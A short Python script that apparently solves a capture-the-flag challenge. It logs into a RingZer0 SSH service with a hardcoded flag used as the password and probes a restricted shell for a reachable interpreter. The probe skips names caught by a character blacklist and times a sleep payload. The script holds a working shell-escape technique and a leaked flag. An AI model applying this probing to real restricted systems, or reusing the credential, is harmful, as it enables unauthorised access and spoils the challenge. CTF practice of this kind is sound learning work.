#!/usr/bin/env python3
import re
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10220
USER = "level3"
PASSWORD = "FLAG-a78i8TFD60z3825292rJ9JK12gIyVI5P"


def read_some(chan, timeout=0.8):
    end = time.time() + timeout
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.2
        time.sleep(0.05)
    return "".join(chunks)


def send(chan, data, delay=0.8):
    chan.send(data)
    return read_some(chan, delay)


def run_prog(prog, sleep_seconds):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    transcript = read_some(chan, 1.5)
    transcript += send(chan, prog + "\n", 0.5)
    t0 = time.monotonic()
    chan.send("import time\ntime.sleep(%r)\nraise SystemExit\n" % sleep_seconds)
    seen = ""
    deadline = time.monotonic() + sleep_seconds + 8
    while time.monotonic() < deadline:
        seen += read_some(chan, 0.3)
        if "Command executed" in seen or "Your input:" in seen:
            break
    elapsed = time.monotonic() - t0
    transcript += seen
    chan.close()
    client.close()
    return elapsed, transcript


def main():
    for prog in ["python", "python3", "perl", "php"]:
        if re.search(r"[bdksc]", prog):
            continue
        try:
            elapsed, transcript = run_prog(prog, 3)
            print("PROG=%s ELAPSED=%.2f" % (prog, elapsed))
            print(transcript[-1000:])
        except Exception as exc:
            print("PROG=%s ERROR=%r" % (prog, exc))


if __name__ == "__main__":
    main()
